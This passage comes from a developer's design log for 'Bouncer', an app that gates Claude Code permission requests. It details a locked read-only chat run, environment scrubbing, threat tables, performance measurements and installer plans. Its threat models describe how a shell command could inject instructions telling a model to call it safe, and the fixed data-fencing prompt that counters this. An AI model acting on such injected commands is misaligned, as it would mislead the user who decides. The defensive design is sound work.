  Code and shows in the stream as `permission_denied`. No Bouncer cards, so no
  loop or deadlock. (Without `--restricted`, run 1 fired the user's hooks,
  inherited 328 `permissions.allow` rules, loaded the claude.ai connectors
  — Gmail and Slack send among them — and read a file outside its folder.)
- "Default: the user's own Claude Code default" can't hold: `--restricted`
  ignores `settings.json`, and the variables below are removed, so Default is
  Claude Code's built-in default for the plan (`claude-opus-5-5` on Pro today,
  read from the stream's `init.model`). The picker shows that real name.
- `--bare` can't be used: it never reads the subscription login.
- Cancel is a kill, not SIGINT (Windows has none for a hidden child). With no
  session saved, a cancelled chat's context is gone: the panel says "New chat".

**The locked command line** (a constant; never built from input, never
weakened):

```
claude.exe -p --input-format stream-json --output-format stream-json --verbose
  --include-partial-messages --restricted --tools Read,Grep,Glob
  --disallowedTools mcp__* --strict-mcp-config --permission-mode dontAsk
  --permission-prompts none --max-turns 8 --no-session-persistence
  --append-system-prompt <the fixed read-only line, SYSTEM_LINE>
  [--model haiku|sonnet|opus|fable]
```

- `--restricted`: no user / project / local settings (hooks, allow rules,
  `apiKeyHelper`), file tools confined to the working folder (an outside read
  is refused: "path outside the working directory"), no `bypassPermissions`.
- `--tools Read,Grep,Glob`: no Bash, Edit, Write, Web, Agent. `--tools` doesn't
  cover MCP, hence `--disallowedTools mcp__*` and `--strict-mcp-config` (the
  init event then lists no MCP servers).
- `dontAsk` + `--permission-prompts none`: anything that would prompt is
  denied, Claude is told not to retry, `AskUserQuestion` is removed.
- `--max-turns 8` is real (`-p` only) though `--help` doesn't list it.
- One live process per chat: each message is one stream-json line on stdin,
  one `result` per turn; context carries across turns (checked with two turns)
  and `--no-session-persistence` leaves no transcript (checked).
- If the installed `claude` rejects any flag (stderr `error: unknown option …`,
  exit 1, before any stream event), the panel says "This Claude Code version
  isn't supported for chat (2.1.x)" and never retries without it.

**Auth, keys and the environment.** Every run reported `apiKeySource: none`
(the claude.ai login, `auth status`: `claude.ai`, `pro`). Bouncer never reads,
stores or passes a key or token. The child's environment drops, by name only
(values never looked at, stored or logged), every variable that can change
auth, endpoint, provider, billing or which login is used: all `ANTHROPIC_*`
(API key, auth token, base URLs, custom headers, model pins, Foundry / AWS
keys), all `CLAUDE_CODE_*` (`USE_BEDROCK`, `USE_VERTEX`, `USE_FOUNDRY`,
`USE_ANTHROPIC_AWS`, `USE_MANTLE`, `SKIP_*_AUTH`, `OAUTH_TOKEN`,
`OAUTH_REFRESH_TOKEN`, `CLIENT_CERT` / `KEY`, `PROVIDER_MANAGED_BY_HOST`,
`SIMPLE`, `ENTRYPOINT` …), `CLAUDECODE`, `CLAUDE_CONFIG_DIR`, all `AWS_*`
(`AWS_BEARER_TOKEN_BEDROCK`, `AWS_SECRET_ACCESS_KEY`, `AWS_PROFILE` …), all
`GOOGLE_*`, `CLOUD_ML_REGION`, `VERTEX_REGION_*`. Prefixes, so new variables
are covered too. Kept: `HTTP(S)_PROXY` / `NO_PROXY` (they route, they don't
authenticate or bill). A run whose `init` reports any `apiKeySource` other
than `none` is stopped at once.

**The binary.** On Windows `claude` on PATH is npm's `claude.cmd` / `.ps1`
shim; spawning a `.cmd` runs cmd.exe, a shell. Only a native executable is
accepted (npm's `node_modules/@anthropic-ai/claude-code/bin/claude.exe`, or the
native installer's `~/.local/bin/claude.exe`; `claude` on macOS);
`.cmd`/`.ps1`/`.bat` and anything else are refused. The full path is shown and
must be confirmed; a changed path (or file) asks again.

**Spawning.** `Command::new(exe)` with the constant argv, the working folder
and the scrubbed environment, no window on Windows, stdin/stdout/stderr piped.
The prompt goes only on stdin, as one line built with `serde_json` (never
string formatting). Model only from the fixed list; an unknown name is refused
before spawning. If the plan can't use a model, Claude Code's error text is
shown.

**Killing the tree.** Windows: the child goes into a Job Object with
`KILL_ON_JOB_CLOSE`; cancel, timeout and quit close it, and so does a Bouncer
crash (the kernel closes the handle). The short gap between spawn and
assignment is harmless: the child starts nothing before a model round trip.
macOS: `process_group(0)` (std), then `kill(-pgid, SIGTERM)` and SIGKILL after
2 s (`kill` declared like `getpeereid` in `relay/unix.rs`); a crash closes
stdin and `claude -p` exits on EOF.

**Limits.** `--max-turns 8`; 5 minutes per message; stopped after 60 s with no
stream event of any kind (thinking, partial and status events count).

**Working folder.** `Bouncer/chat` next to the rules file: created owner-only,
checked like the rules folder (no link, nobody else can write), and refused
unless empty. Picking a project comes in Phase 7.

**Output.** Rust reads the line-delimited JSON (1 MB per line cap; garbage and
unknown types skipped) and sends the page only typed events: text deltas,
tool use as a chip (tool name and target, hidden characters made visible),
denials, turn end with its error kind, the model name, and plan usage.
Thinking, tool results (file contents) and raw stderr never reach the page;
a failure shows its exit code or Claude Code's error line. The page renders
with `textContent` (`pre-wrap`), never HTML.

**History.** None in Phase 6: chats live in memory only, nothing on disk.

**Cost.** Chat counts against the Claude plan. The stream's `rate_limit_event`
carries the plan's 5-hour and 7-day usage; the
panel shows "Runs your Claude Code · counts against your plan" with those two
numbers. `total_cost_usd` is an API-price estimate, misleading on a plan: not
shown.

**Starting from an existing session (6d, checked, not built).** `-p --resume
<session-id> --fork-session` with the locked flags, from the empty chat folder:
the copy got a new session ID and knew the original's context; the original
transcript was byte-identical (same SHA-256 and mtime) and no new transcript
appeared (`--no-session-persistence`); tools stayed Read / Grep / Glob in the
empty folder. Bouncer never reads the transcript: Claude Code loads it by ID
(any project on the machine). Docs: forking a session still running in the
background resumes a copy with these flags; an interactive one is only read.
The ID comes from the session list (hook events), must be a UUID (checked
before spawning), and is the only variable argv. The copy re-sends that
session's whole history, so a big session costs more usage: the panel says so.

| Threat | Fix |
| --- | --- |
| Command / argument injection through the prompt | Constant argv; prompt only on stdin as a `serde_json` line; model from a fixed list; session ID must be a UUID |
| Chat run takes actions on the machine | `--restricted`, `--tools Read,Grep,Glob`, `dontAsk`, `--permission-prompts none`: nothing prompts, the rest is denied |
| Connectors / MCP act for the chat (Gmail, Slack send) | `--strict-mcp-config`, `--disallowedTools mcp__*` |
| The user's allow rules or hooks apply to chat | `--restricted` ignores the settings files |
| Chat reads outside its folder | `--restricted`; an empty owner-only folder |
| Billed through an API key or another provider | Auth / endpoint / billing variables removed; any `apiKeySource` but `none` stops the run |
| A flag silently dropped by an older `claude` | Unknown option → "isn't supported for chat", never a retry without it |
| A shell runs (`.cmd` shim) | Native executable only; full path shown and confirmed |
| Model output injects markup | `textContent` only, same as agent text |
| Hung or runaway child, left-over children | 5 min / 60 s silent deadlines, cancel, quit: the whole tree is killed (Job Object / process group) |
| Output flood | 1 MB per line, garbage skipped |
| Secrets in chat history | No history in Phase 6; tool results never kept |
| Transcripts written | `--no-session-persistence`; a fork leaves the original untouched |

PRs:

- **6a — chat runner (core).** Binary check, locked argv, environment
  scrubbing, spawn, prompt line, stream parser, deadlines, tree kill. Tests
  against a fake `claude` (an example binary that records argv, stdin and
  environment names, replays fixtures, hangs, floods, or starts a grandchild)
  and the parser against the recorded audit runs. TESTS.md C1–C16.
- **6b — chat panel.** Panel, cancel, "New chat", model picker with the real
  Default name, usage line, the note, `claude` missing / unsupported / path
  confirm in Settings, new commands in the allow-list. C17 on.
- **6c — checks.** Real clicks on the test instance, hand check (a real chat),
  docs.
- **6d — start from a session.** Fork a session from the list, read-only as
  above. Its own rows.

**6b plan (2026-10-09, after #21 / v0.6.0).** Prototype v0.21 has the
panel's states (first run, empty, answering, tool and denial, errors,
cancelled, Settings' claude path). Decisions inside Charan's brief:

- The panel has a fixed height (400 × 460, under the open max height): a
  streaming answer never resizes the window, and only the log scrolls. Text
  deltas are appended in place; the island isn't rebuilt per delta.
- The confirmed path lives in `Bouncer/claude-path.txt` (owner-only, checked
  like the rules file, written atomically). A send re-finds `claude` and
  runs only if it's the confirmed file; otherwise the panel asks again.
- One chat at a time, one worker thread owning it; the page holds the
  transcript (memory only). Switching model ends the chat (a "New chat · Sonnet"
  line); the head's "New chat" clears it. Quitting kills the chat's tree.
- Default's real name shows after its first reply (the stream's `init`): a
  probe would cost a run.
- A card arriving while you type in the chat: the keyboard goes nowhere
  (not to Deny), so a space or Enter in mid-sentence can't answer the card.
- Entry: a chat button next to the gear in the session list; opened on
  purpose, it takes the keyboard. Esc closes it; the chat keeps running.

**6b checks (2026-10-09).** Test instance A (scratch rules, its own pipe,
WebView2 folder and debug port, the fake `claude` first on PATH) and B
(playground rules, the real `claude`), real clicks and keys behind the guard
on a black backdrop. Screenshots: `design/screenshots/chat/`.

CPU, % of one core, app + WebView2 (the `claude` child left out), 60 s:

| Case | Result |
| --- | --- |
| Session list open, idle (baseline) | 1.7% |
| Chat panel open, idle, keyboard in the message box | 2.6% with a blinking caret → **1.1%** (`caret-animation: manual`) |
| Streaming (fake, 20 deltas/s, 75 s answer) | 81.2% one update per word → 30.5% page batching 4/s → **15.0%** worker batches 2/s + the log scrolls on its own layer |
| Streaming, by process (20 s) | app 1.4, WebView2 browser 0.3, GPU 4.8, renderer 5.9 |

Every update is a frame of the whole transparent window (the cost the motion
budget found); streaming lasts only as long as an answer.

Real-click results: open via the chat button (keyboard in the message box);
first run shows the full path, Send disabled; Settings' Confirm writes the
canonical path, × goes back to the chat; Shift+Enter a new line, Enter sends;
tool chip, denial, answer, plan use and Default's name (the fake's); Cancel:
"Cancelled.", "New chat", no `claude` left; Fable / plan error, unsupported,
crash; Tab order and Esc; a card mid-stream (below); the app force-stopped
with a chat open: no `claude` left (twice). Real chat (B, Haiku): tool chip,
denial, answer, plan use; the playground's `chat` folder still
empty, no transcript, no history written; the `claude-path.txt` the test
confirmed in the playground was deleted afterwards.

Found by these checks and fixed:

- A card arriving while typing: the card's arm re-render put the keyboard on
  Deny and the typed space denied it. Now it stays nowhere for that card
  (`heldCard`, tested); Tab still reaches Deny.
- One update per streamed word cost 60–80% of a core (above).
- A blinking caret repaints for as long as the box has focus (above).
- A real run's long path widened the log: answers stopped wrapping. The log's
  column is capped (`minmax(0, 1fr)`, tested); a cut chip shows all on hover.
- The message box was skipped by focus restore and Tab (`textarea` missing
  from the lists); a disabled control could take the restore and strand the
  keyboard.

Review of #22 (Charan), fixed:

- Haiku described itself as able to edit and run commands. Every run now
  gets one fixed line (`--append-system-prompt`, a constant in the locked
  command line, C10): a read-only chat inside Bouncer, Read / Grep / Glob in
  an empty folder, no edits, commands or web. Real Haiku, asked: "I can't
  edit or write files, run commands, or use the web."
- Esc in Settings opened from the chat closed both; now it closes Settings
  and returns to the chat with the keyboard in the message box (C31).
- Privacy: the screenshots that showed a real path or plan use were retaken
  with the path and plan use covered and labelled; the prototype's sample
  paths and the chat fixtures' plan use are neutral now; the PR branch was
  rewritten so no commit holds the old images.

Phase 6 is done when:

- [x] Chat round-trip through `claude -p` with no API key (`apiKeySource: none`; C16, C30)
- [x] Injection, hostile-output, cancel, timeout and quit tests pass on Windows and macOS (CI, #21 and #22)
- [x] Chat runs can't act: no tool but Read / Grep / Glob in an empty folder, nothing prompts
- [x] No auth / endpoint / billing variable reaches the child; a key source stops the run
- [x] A rejected flag shows "isn't supported for chat" and never retries without it
- [x] Nothing about a chat is written to disk
- [x] fmt, clippy, tests and `check-tests` green locally and in CI
- [x] Hand check 3 (Charan): one real chat on the dev app (`docs/TESTS.md`), 2026-10-12
- [ ] 6d: start a chat from a copy of a session

**6c (2026-10-12).** No Windows user name left in the tree: the sample
paths in four Rust tests now use `dev`, and the island's Phase 2 approval
screenshot has its path covered and labelled (the chat fixtures' plan use
was made neutral in #22). README: a Chat section. Hand check 3 written for
Charan.

Manual checks:

- 2026-10-12, hand check 3 (Charan, dev app, playground rules, Claude Code
  2.1.295, Haiku): passed. Path confirmed in Settings, Esc back to the chat;
  asked what it can do, it said read-only (Read, Glob, Grep; no edits,
  commands or web); `claude.exe` went from 13 to 14 with the chat open and
  back to 13 after Quit; Cancel showed "Cancelled." and "New chat"; + cleared
  the panel; the chat folder stayed empty. Step 4: Haiku didn't try the read
  at all (it said `../rules.toml` is outside its folder), so no "Read" chip
  or denial showed: the fixed read-only line makes it decline first. The
  lock itself (a read attempt denied) is covered by C16 / C30. Seen: answers
  show Markdown as raw text (`**bold**`, `- ` lists, backticks).

## Roadmap after Phase 6c (Charan, 2026-10-12)

The order from here. Each item is its own PR (one agent per PR in h), and each
runs the four stages (Audit → Implement → Test → Verify) with its tests,
`docs/TESTS.md` rows and green CI; nothing merges without Charan's OK.

| # | What | Notes |
| --- | --- | --- |
| a | Markdown in chat answers | Headings, paragraphs, lists, bold / italic, inline code, code blocks (the diff pane's tokenizer): elements we build, filled with `textContent` only. Links show as text and are never clickable. No new dependency. |
| b | 6e "Explain this request" | A button on a permission card asks the read-only chat what the command does and what could go wrong. The command goes in as text (the prompt on stdin, never argv). Allow / Deny keep working (arm delay, focus rules) while it answers; it never decides anything. A card still comes first. |
| c | Windows release | Phase 9's Windows part, pulled forward: installer, GitHub release on tags (checksums, attestations), README with a demo GIF and install / uninstall steps. Audit first: the signing options and their cost ($0 if possible). Includes the pre-release fixes from `docs/COMPARE.md`: measure memory use (app + WebView2, idle and with a card) next to the CPU numbers; a per-user installer (no admin) with a clean uninstall (our hook entries removed only with the diff and a yes); autostart, off by default; SmartScreen and Defender notes with checksums; Settings warns when installed hooks are missing events, one click re-installs (pulled forward from Phase 9); one shortcut that jumps to the waiting card and never approves. |
| c2 | Questions in the island | Answer Claude Code's questions (AskUserQuestion) in the island, with Allow's 600 ms arm delay (backend and page) and its keyboard rules (focus never on an answer that acts, Enter never answers, a question arriving while typing takes no keys). Today they go to the terminal (A10). |
| d | File drop (Phase 7) | Drop a file, then choose "Is this safe to run?" or "Ask about it". Read-only; nothing is sent before Charan confirms. |
| e | Music (Phase 8) | Within the motion and CPU budget. |
| f | 6d "Ask about this session" | Fork a session read-only (Phase 6 audit, "Starting from an existing session"). |
| g | Mac release | Phase 9's Mac part, tested on a real Mac (the checklist under Phase 9). |
| h | Other agents | For each (Codex, Cursor, Antigravity CLI (Gemini CLI is now enterprise only), Copilot CLI, others): audit first whether its hooks can block a tool call. Yes: full approvals. No: watch-and-flag only, clearly labelled as such. One agent per PR. |
| i | Linux build | Optional. |

**Goal (Charan):** on Windows, Bouncer must be clearly better than Coucou
where it matters: safety, CPU and memory, reliability. Before the release PR
(c), `docs/COMPARE.md` sets out, from Coucou's public source (read, never
installed or run): what they have, what we have, where we're better, where
we're behind, and what to fix before release.

**Roadmap a: Markdown in chat answers (2026-10-12).** `src/markdown.ts`
reads an answer into blocks (paragraphs, headings, lists, quotes, rules,
fenced code) and pieces (bold, italic, inline code); `main.ts` builds the
elements and fills every piece through `agentText` (`textContent`, hidden
characters as tags). Links come out as their words and address in plain
text: no `<a>` anywhere. The answer so far is read again on each streamed
batch (twice a second at most), so lists and code blocks form as it streams.
No new dependency. Checked on the test instance (real clicks, the fake's
`md` answer): blocks as expected, no links, the tag shown as text; 6.5% of a
core while streaming (30 s), no worse than before. C32–C33.

**Roadmap b: 6e "Explain this request" (2026-10-12).**

Audit. The card already has everything needed: the desk's view holds each
waiting request's tool and whole command (hidden characters as `\u{…}`), and
the Phase 6 runner gives a locked chat. Decisions inside Charan's brief:

- The page sends only the card's request ID (`explain`); the backend takes
  the command from the waiting request itself, never text from the page.
- Shell commands only (Bash, PowerShell): "what the command does". Write and
  Edit already show their whole content and diff on the card.
- Its own run of the locked chat (the same constant command line, confirmed
  `claude`, empty folder, limits, environment), one message, one at a time.
  Not the chat panel's conversation: a card can come while a chat streams.
  The model is the panel's choice (Default unless changed).
- The prompt (core, `explain_prompt`) is fixed wording: what it does, then
  what could go wrong, never whether to allow; the command is data, fenced by
  more `~` than any run in it, so it can't close the fence and pose as the
  instructions. It goes on stdin as one `serde_json` line like every prompt.
- It ends when answered, on Stop (`explain_stop`), at quit, when another one
  starts, and whenever a view comes without its card (`show`, which every
  queue change goes through: answered, timed out, gone). Each run has a
  number, so an old run finishing never clears a newer one on the same card.
- The page: a dashed "Explain this command" under Deny / Allow. The box goes
  below them at a fixed height (132 px of text, then it scrolls): the
  buttons never move and the window doesn't resize while it streams. Its
  text is filled in place (twice a second at most, as chat), so the card
  isn't rebuilt under the mouse and a click on Deny is never lost. Allow
  re-arms (600 ms) whenever the box opens or closes, in case the island sits
  at the screen's bottom and the window had to move. Explain, Stop and Hide
  are one control (one key), so the keyboard stays on it, never Allow.
- "A card still comes first" holds: the box lives inside the card, below
  its buttons, and nothing else about the card changes.

| Threat | Fix |
| --- | --- |
| The page (or anything in it) gets other text explained or sent | Only an ID goes up; the text comes from the waiting request; a card not waiting → `gone` |
| The command talks the model into "it's safe, allow it" | Fixed wording asks for no verdict and calls the command data; the fence can't be closed early; the box says "Can be wrong · you decide"; nothing it says changes the card, the rules or the risk |
| The explanation answers the card | No answer path in it (tested by reading the source); Deny / Allow unchanged |
| Buttons move under the mouse, or a click is lost to a rebuild | Box below the buttons, fixed height, filled in place; Allow re-arms on open / close |
| Keyboard lands on Allow | One key for Explain / Stop / Hide; the keyboard-arrival rule still goes to Deny |
| A run outlives its card | Stopped with every view that lacks the card, on Stop, at quit, by the chat limits |
| Argv or lock weakened | The same constant command line (C10); the prompt only on stdin (E2) |
| Model text injects markup | Text nodes only (Markdown as roadmap a); UI11 |

Done when:

- [x] Explain on a shell card streams an answer from the locked chat; other tools have no button
- [x] Only the request ID goes up; hostile commands stay data on stdin; argv locked (E1, E2)
- [x] Deny / Allow work while it answers; buttons never move; Allow re-arms; focus never on Allow (E4–E6)
- [x] It stops with Stop, the card leaving and quit; its `claude` is gone (E7)
- [x] Prototype v0.23 has the state and a build-spec rule; `docs/TESTS.md` E1–E8
- [x] fmt, clippy, tests and `check-tests` green locally; CI on the PR

Checks (2026-10-12), test instance (scratch rules, its own pipe, WebView2
folder and debug port, the fake `claude` first on PATH; a black backdrop;
real clicks and keys behind the guard; requests sent through the scratch
relay). Screenshots: `design/screenshots/explain/`.

- Not confirmed yet: "Confirm the claude path in Settings first.", buttons
  unmoved. After confirming in Settings: the answer streams in, the island's
  height stays the same (570.95 px in both samples) and Deny / Allow stay put.
- Deny mid-stream on a risky card: Claude Code got the deny; the
  explanation's `claude` was gone within 1.5 s.
- Allow re-armed: disabled at the Explain click, armed 600 ms later.
- Keyboard: focus on Stop; Space → "Stopped." and Hide; Enter on Hide → the
  button back, focus on it; Enter on it → explaining again.
- Review of #28 (Charan): a click on Explain that also gave the island the
  keyboard put focus on Deny (A2), so a Space then denied. Fixed: a press on
  Explain or its box that takes the keyboard keeps it there
  (`arrivalFocus`); any other arrival (the tray, the gear, a click elsewhere
  on the card) still goes to Deny, never Allow. Rechecked with real clicks:
  Explain without the keyboard → focus on Stop, Space stopped it (no
  answer); a click on the card's title → Deny; a click in the box → its
  button.
- "Always allow…" and Explain together (Charan asked where Always allow
  went): it shows only when the backend offers a rule, unchanged by this
  PR. The check's cards had none: `ls`, `cargo build` and `pwd` are allowed
  by the default rules ("Would auto-allow"), the risky one never gets one,
  a pipe or a `#` comment isn't offered, and the instance's session came from
  a fixture whose project folder doesn't exist here. A card from a real
  project (`terraform plan`): Deny, Allow once, Always allow… and Explain;
  with the explanation open, Always allow… previews the exact rule and
  Cancel brings the buttons back.
- The app stopped with a card and an explanation up: the relay printed
  nothing (fail safe); a card left 100 s timed out as usual.
- Once, early on, a Space on Stop closed the whole box instead of showing
  "Stopped."; not reproduced in three tries since (recorded with key and
  click events). Watch for it.
- CPU, % of one core, app + WebView2 (the `claude` child left out): a card
  with the cursor on it 4.8%; while an explanation streams (8 s, the fake
  sends a piece every 200 ms) 20.7%; answered and still up 5.7–7.1%; box
  closed 6.3%. Streaming lasts only as long as the answer.

**Roadmap c: Windows release (audit 2026-10-12, decisions Charan 2026-10-12).**

Audit. Read: `docs/COMPARE.md`, Phase 9, `tauri.conf.json`, `bin/bouncer.rs`,
`hooks.rs`, `main.rs` (tray, `about`, `hook_status`), the Settings screen,
the CI workflows; Tauri's Windows installer guide; the signing options.

What the plan had wrong or missing:

- **No MSI.** Tauri's MSI installs per machine (admin). NSIS installs per
  user under `%LOCALAPPDATA%`, no admin (Tauri's default `currentUser`).
  `bundle.targets` was `"all"` (both): NSIS only.
- **Installed users had no way to add the hooks.** Only `bouncer
  install-hooks` in a terminal could; Settings showed the command as text.
  The installer ships `bouncer-hook.exe` and `bouncer.exe` beside the app,
  and Settings does install / re-install / remove itself (diff, confirm,
  dated backup, atomic write: rule 6, the same code as the CLI).
- **The version was `0.0.0`** everywhere; installer upgrades need a real
  one. It now comes from the release tag (Cargo, `tauri.conf.json`, the
  installer).
- **A tag on every merge** would publish a release per merge. From now on a
  tag means a release (`v*.*.*`, first `v0.7.0`); the old `v0.5.x` /
  `v0.6.x` tags never trigger it.
- **User data isn't in the app ID's folders.** Rules, preferences, history
  and the chat folder are in `%APPDATA%\Bouncer`; WebView2's data is under
  `%LOCALAPPDATA%\io.github.charanp11.bouncer`. The uninstaller's data
  option removes exactly those two, only when ticked.

Signing (cost, what users see):

| Option | Cost | Result |
| --- | --- | --- |
| Unsigned | $0 | SmartScreen "Windows protected your PC", Unknown publisher → More info → Run anyway; Edge may say "not commonly downloaded". Smart App Control (when on) blocks it with no override. |
| SignPath Foundation | $0 | Publisher "SignPath Foundation"; OSI license, CI-built releases, MFA, a manual approval per release, an existing release with some reputation (their call). SmartScreen warnings fade with downloads. |
| Azure Artifact Signing | ~$9.99 / month | Own name; individuals in the US / Canada only, ID check; reputation still builds over time. |
| Certum open-source certificate | ~€49 | Removes "Unknown publisher"; SmartScreen effect disputed; certificates now at most 459 days. |
| OV certificate (other CAs) | ~$150–300 / year | As Certum. |

Decisions (Charan, 2026-10-12):

1. v0.7.0 ships unsigned with the SmartScreen walkthrough, SHA-256
   checksums and attestations; apply to SignPath once it's out. The release
   workflow keeps a slot for a signing step.
2. Shortcut: `tauri-plugin-global-shortcut` (approved new dependency,
   pinned; deny and npm-audit stay green). Default Ctrl+Alt+B, can be
   turned off in Settings; it opens the island and focuses Deny, never
   approves.
3. Tags: a tag means a release; the workflow runs only on `v*.*.*` tags
   created from now on and makes a **draft** (Charan presses Publish).
4. Uninstall's "Also delete my Bouncer data" box: the one documented
   exception to "one wipe path". Unticked by default, uninstall only,
   removes only `%APPDATA%\Bouncer` and the WebView2 folder.
5. First release: v0.7.0.
6. Before the release: check where Bouncer works (Claude Code in a
   terminal, the VS Code extension, the Claude desktop app's Code tab),
   playground hooks only: do our hooks fire, PermissionRequest included,
   and does Allow / Deny from the island reach it. Results in the README's
   "What it can't do", with Claude Code on the web (cloud), which can't be
   seen.
7. After the release, the roadmap order becomes: v0.8 questions (c2), v0.9
   file drop (d), other agents one per release (h), Ask about this session
   (f), Mac (g), music (e), Linux (i, optional). One feature per release.

PRs, in order (each its own four stages, `docs/TESTS.md` rows, green CI,
Charan's OK before merging):

| # | PR | Done when |
| --- | --- | --- |
| c-1 | Audit and memory (docs) | This section; memory measured next to the CPU numbers; `COMPARE.md` updated |
| c-2 | Hooks in the app | Settings shows installed / incomplete / moved / missing; install, re-install and remove from Settings with the diff, Confirm, dated backup and atomic write; the CLI unchanged in behaviour, sharing the code |
| c-3 | Autostart | Settings switch, off by default; per-user `Run` key only; off removes only our value |
| c-4 | Shortcut | Ctrl+Alt+B opens the island with the keyboard on Deny (or the list with no card); never approves; Settings turns it off; registration failure is harmless |
| c-5 | Installer | NSIS only, per user, no admin; relay and CLI beside the app; version from the tag; uninstall offers hook removal (diff, y/N, backup) except during upgrades and silent runs; data box unticked by default; install → use → uninstall on the test instance gives back the scratch `settings.json` byte for byte |
| c-6 | Release workflow | On `v*.*.*` tags only: checks, build, `SHA256SUMS.txt`, build attestation, draft release with notes; write permissions only in that job; a signing slot |
| c-7 | README and demo GIF | What Bouncer is, demo GIF (no real paths or plan use), install / verify / uninstall, SmartScreen and Defender notes, what it can't do (with the surfaces check, decision 6); then the roadmap order (decision 7) |

Memory (c-1, 2026-10-12). Release build (`--release`, custom protocol)
from a scratch target, its `%APPDATA%` and `%LOCALAPPDATA%` pointed at a
scratch folder (so rules, history and WebView2 data stayed there), on the
real pipe while no other Bouncer ran. Sampled once a second for 60 s over
the app and every process under it (8: the app and WebView2's). "Private"
is the private working set, Task Manager's "Memory" column; average / peak.

| Case (60 s) | Private, all (MB) | App alone (MB) | Working set incl. shared (MB) | Private bytes (MB) |
| --- | --- | --- | --- | --- |
| Idle, no session | 93.1 / 95.0 | 5.1 | 397.7 / 401.8 | 143.4 / 145.6 |
| A card up (Bash request) | 103.2 / 115.6 | 5.1 | 410.5 / 419.6 | 156.8 / 167.7 |
| After the card timed out (session listed) | 102.7 / 109.5 | 5.1 | 410.5 / 416.9 | 155.9 / 162.8 |

WebView2 is ~95% of it; our Rust process is 5 MB. A card adds ~10 MB and
it stays about level after (no climb across the 60 s). Coucou not measured:
that means installing it, which belongs on a separate test machine, not
this PC. The chat runs Claude Code, whose memory is its own and not counted.

| Threat | Fix |
| --- | --- |
| Installer needs admin, or writes outside the user's folders | NSIS `currentUser`; no MSI |
| Uninstall leaves hooks that point at a deleted relay | Uninstall offers removal with the diff; a "no" says what Claude Code will show and how to remove them later |
| Upgrade removes the hooks | The hook step is skipped in update mode and silent runs; the install folder (and so the hook path) stays the same |
| Uninstall deletes data by surprise | The data box is unticked; it removes only the two named folders; documented as the one exception to "one wipe path" |
| Settings writes `settings.json` silently | The same rule-6 path as the CLI: diff shown, Confirm, dated backup, atomic write, refused if the file changed meanwhile; shared code, shared tests |
| A shortcut approves | It only opens the island and focuses Deny (arrival rule); tested by reading its handler; Allow keeps its arm delay |
| A shortcut taken by another app | Registration failure is ignored (the island works without it); Settings can turn it off |
| Autostart behind your back | Off by default; only our value in the per-user `Run` key, removed when turned off |
| Tampered download | Built only by CI from a tag; `SHA256SUMS.txt`; GitHub build attestation; draft until Charan publishes |
| Release job abused | Only it gets `contents: write`, `id-token: write`, `attestations: write`; Actions pinned by SHA; no secrets until signing |
| WebView2 missing on install | The installer's bootstrapper fetches it (the installer's only network use; the app still makes none); documented |
| Unsigned binary flagged | README walkthrough, checksums, attestation; Defender false-positive report link; SignPath after v0.7.0 |

**c-2: hooks in the app (2026-10-12).** The CLI's file code (dated backup,
atomic write, changed-meanwhile refusal) moved into `core::hooks` as
`plan` → `Change::diff` → `Change::write`; the CLI and Settings both use
it, and the CLI's output is unchanged. `hooks::status` checks every event
for our hook running the relay beside the app, with its timeout:
installed, incomplete, another copy (moved) or not installed. Settings
offers Install… / Re-install… / Remove…: `hooks_preview` returns the file,
the diff (redacted: its context lines can hold a token from `env`) and a
single-use id; an armed "Write changes" sends only the id (`hooks_write`).
Prototype v0.24 ("Settings · hooks"). TESTS I8, I9.

- [x] Status in Settings: installed / incomplete / another copy / not installed (I8)
- [x] Install, re-install, remove from Settings with diff, armed confirm, single-use id, backup, atomic write (I9)
- [x] The CLI behaves as before (I1–I7 unchanged, its tests pass)
- [x] Test instance (scratch `CLAUDE_CONFIG_DIR`, page-level clicks over CDP): a Write before the arm did nothing; the token in the context showed as `[redacted]`; install then remove gave back the exact bytes, a backup each time; one event removed by hand → Incomplete, Re-install → Installed; Cancel and a file changed under the open diff wrote nothing ("changed meanwhile; try again")

**c-3: Start with Windows (2026-10-13).** `core::autostart`: one value,
`Bouncer` (the quoted app path), in `HKCU\…\CurrentVersion\Run`; no
admin. The value is the setting (nothing in `preferences.json`), so the
switch always shows what Windows will do. Off deletes only a value whose
program has this app's file name; someone else's `Bouncer` value stays.
Debug builds can use another key (`BOUNCER_AUTOSTART_KEY`, ignored in
release: R13, checked by CI in a release build), so tests and the test
instance never touch the real `Run` key. Not offered off Windows yet (the
row is hidden; roadmap g). Prototype v0.25. TESTS W2.

- [x] Off by default; on / off from Settings; only our value (W2)
- [x] Test instance (page-level clicks, a test key): Off → On wrote the quoted path; On → Off removed it; the real `Run` key was the same before and after

**c-4: Shortcut (2026-10-13).** `tauri-plugin-global-shortcut` pinned at
`=2.4.0` (2.4.1 was three days old), used from Rust only: no plugin
permission is granted to the page. Ctrl+Alt+B runs `open_island`, the tray's
"Open Bouncer": the island opens with the keyboard, and the page's arrival
rule puts it on Deny when a card is up. `preferences.json` gains `shortcut`
(on by default); Settings' switch saves it and registers or drops the keys.
A failed registration only sets "taken" (the hint says so). Registered after
the second-launch check. Prototype v0.26. TESTS W3.

- [x] Ctrl+Alt+B opens the island, Deny focused with a card up, nothing answered (W3)
- [x] Settings turns it off and on; taken by another app is harmless and shown
- [x] Test instance: while it ran, a second registration of Ctrl+Alt+B from PowerShell failed (it held the keys), so the key press reached only Bouncer; with a Bash card up, Ctrl+Alt+B moved focus from the page body to that card's Deny, Allow untouched, the relay still waiting (it printed nothing when the app was stopped); off → keys free and `"shortcut": false` saved; held by PowerShell → on reports taken; released → on holds them again; app stopped → keys free

**c-5: Installer (2026-10-13).** NSIS only (`bundle.targets`: nsis, app,
dmg; no MSI), `installMode: currentUser` → `%LOCALAPPDATA%\Bouncer`, no
admin. `scripts/bundle.mjs` builds the relay and the CLI in release, copies
them to `crates/app/binaries/<name>-<triple>` and runs `tauri build` with
`tauri.release.json` (just `externalBin`; kept out of `tauri.conf.json`
because every plain cargo build would then need them). Installed beside
the app: `bouncer-app.exe`, `bouncer-hook.exe`, `bouncer.exe`,
`uninstall.exe`. Installer: **2.24 MiB** (2,353,157 bytes), version still
0.0.0 until the release workflow (c-6) sets it from the tag.

Uninstall (`installer-hooks.nsh`, on Tauri 2.12.1's template):
- Before the files go: `bouncer.exe uninstall-hooks --uninstalling` in its
  own console (the CLI: diff, y / N, dated backup, atomic write). The flag
  puts why it asks ("Bouncer is being uninstalled… Installing Bouncer
  again next? Answer N")
  right above the question, says what a "no" means, and waits for Enter.
  Skipped in update mode, silent / passive runs, and whenever an installer
  runs the uninstaller (below).
- After: Tauri's "Delete the application data" box (unticked) removes the
